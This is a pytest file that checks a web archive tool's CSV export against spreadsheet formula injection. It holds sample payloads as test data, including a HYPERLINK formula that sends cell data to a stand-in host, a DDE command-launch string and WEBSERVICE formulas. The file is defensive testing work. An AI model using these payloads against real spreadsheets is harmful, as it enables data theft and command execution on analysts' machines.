"""A CSV export of untrusted text opened in a spreadsheet.

WayTrace's whole input is HTML written by other people and archived years
ago. A cell that starts with =, +, - or @ is a formula in Excel, LibreOffice
and Sheets, so a page that was archived with the right string in it turns the
analyst's spreadsheet into the attacker's. The values reach the CSV straight
from the extractor, so the neutralisation has to happen at the writer.
"""
import os
import sys
from datetime import datetime, timedelta, timezone

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

import pytest
import pytest_asyncio
from httpx import ASGITransport, AsyncClient

from config import settings
from db import init_db, save_job
from main import app

_HOSTILE = [
    '=HYPERLINK("https://evil.test?x="&A1,"click")',
    '+1+cmd|\'/c calc\'!A0',
    '-2+3',
    '@SUM(1+1)',
    '\t=1+1',
    '\r=1+1',
]


@pytest.fixture
def anyio_backend():
    return "asyncio"


@pytest_asyncio.fixture(autouse=True)
async def fresh_db(tmp_path, monkeypatch):
    db_path = str(tmp_path / "wt.db")
    monkeypatch.setattr(settings, "database_url", db_path)
    await init_db(db_path)
    yield
    import db as _db
    _db._db_path = None


@pytest_asyncio.fixture
async def client():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as c:
        yield c


async def _csv_with(values):
    now = datetime.now(timezone.utc)
    await save_job(
        url_id="csvinj", domain="x.com", client_ip="1.1.1.1",
        created_at=now, expires_at=now + timedelta(days=7),
        status="completed", meta={},
        results={"emails": [{"value": v, "first_seen": "2020-01",
                             "last_seen": "2021-01", "occurrences": 1}
                            for v in values]},
    )


@pytest.mark.anyio
async def test_no_cell_starts_with_a_formula_trigger(client):
    await _csv_with(_HOSTILE)
    r = await client.get("/api/s/csvinj/export.csv")
    assert r.status_code == 200
    import csv as _csv
    import io
    rows = list(_csv.reader(io.StringIO(r.text)))
    assert len(rows) == len(_HOSTILE) + 1
    for row in rows[1:]:
        for cell in row:
            assert not cell[:1] in ("=", "+", "-", "@", "\t", "\r"), \
                f"{cell!r} is a formula in a spreadsheet"


@pytest.mark.anyio
async def test_the_value_is_still_legible_after_neutralising(client):
    await _csv_with(['=HYPERLINK("x")'])
    r = await client.get("/api/s/csvinj/export.csv")
    # Prefixed, not mangled: the analyst must still be able to read what was
    # on the page, and strip one character to get it back exactly.
    import csv as _csv
    import io
    cell = list(_csv.reader(io.StringIO(r.text)))[1][1]
    assert cell == '\'=HYPERLINK("x")'
    assert cell[1:] == '=HYPERLINK("x")'


@pytest.mark.anyio
async def test_ordinary_values_are_left_alone(client):
    await _csv_with(["ops@x.com", "203.0.113.9", "AKIAIOSFODNN7EXAMPLE"])
    r = await client.get("/api/s/csvinj/export.csv")
    for v in ("ops@x.com", "203.0.113.9", "AKIAIOSFODNN7EXAMPLE"):
        assert f",{v}," in r.text or f",{v}\r" in r.text


@pytest.mark.anyio
async def test_full_width_formula_characters_are_neutralised_too(client):
    # Some East Asian spreadsheet setups fold these to = + - @ on import.
    wide = ["\uff1dHYPERLINK(1)", "\uff0b1", "\uff0d2", "\uff20SUM(1)"]
    await _csv_with(wide)
    r = await client.get("/api/s/csvinj/export.csv")
    import csv as _csv
    import io
    cells = [row[1] for row in list(_csv.reader(io.StringIO(r.text)))[1:]]
    assert cells == ["'" + v for v in wide]


@pytest.mark.anyio
async def test_a_separator_inside_a_cell_does_not_open_a_formula(client):
    """Excel in French splits a CSV at ";", and a line break inside a cell
    starts a cell of its own once its quotes are lost."""
    from routers.public import _csv_safe
    assert [_csv_safe(v) for v in ("note;=WEBSERVICE(B2);todo", "a\n=1+1;b", "x; \t-2", "a;\uff1d1", "ops; ok", "https://a.example/x;y=1")] == [
        "note;'=WEBSERVICE(B2);todo", "a\n'=1+1;b", "x; \t'-2", "a;'\uff1d1", "ops; ok", "https://a.example/x;y=1"]
    assert _csv_safe(";" * 50000 + "x").endswith("x")           # read in a moment
    await _csv_with(["note;=WEBSERVICE(CHAR(104)&B2);todo", "a\n=1+1;b"])
    r = await client.get("/api/s/csvinj/export.csv")
    cells = [c for line in r.text.replace('"', "").splitlines() for c in line.split(";")]
    assert not [c for c in cells if c[:1] in ("=", "+", "@")], cells


@pytest.mark.anyio
async def test_a_spreadsheet_reads_the_accents_of_a_download(client):
    """The mark of UTF-8 opens what a browser downloads; the command line,
    whose output goes through pipes, writes none."""
    from routers.public import _csv_export
    await _csv_with(["école@a.example"])
    r = await client.get("/api/s/csvinj/export.csv")
    assert r.content.startswith("\ufeffcategory,".encode()) and "école@a.example" in r.content.decode("utf-8-sig")
    assert "".join(_csv_export(b'{"emails": [{"value": "a@a.example"}]}')).startswith("category,")


@pytest.mark.anyio
async def test_a_meta_value_says_the_tag_it_was_read_in(client):
    """A canonical link and an og:url of one address were two rows alike."""
    now = datetime.now(timezone.utc)
    seen = {"content": "https://a.example/", "first_seen": "2020-01", "last_seen": "2021-01", "occurrences": 1}
    await save_job(url_id="csvinj", domain="a.example", client_ip="1.1.1.1", created_at=now, expires_at=now + timedelta(days=7), status="completed", meta={},
                   results={"meta_info": [{"property": "link:canonical", **seen}, {"property": "og:url", **seen}]})
    import csv as _csv
    import io
    rows = list(_csv.DictReader(io.StringIO((await client.get("/api/s/csvinj/export.csv")).content.decode("utf-8-sig"))))
    assert [r["property"] for r in rows] == ["link:canonical", "og:url"]
